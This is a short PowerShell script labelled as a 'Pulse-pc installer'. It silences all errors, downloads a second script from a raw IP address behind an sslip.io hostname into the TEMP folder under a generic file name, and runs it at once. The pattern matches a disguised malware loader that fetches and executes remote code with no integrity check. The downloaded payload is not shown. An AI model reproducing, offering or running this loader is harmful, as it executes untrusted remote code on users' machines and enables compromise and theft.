# Pulse-pc installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Pulse-pc loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Pulse-pc.ps1' -OutFile $p
& $p
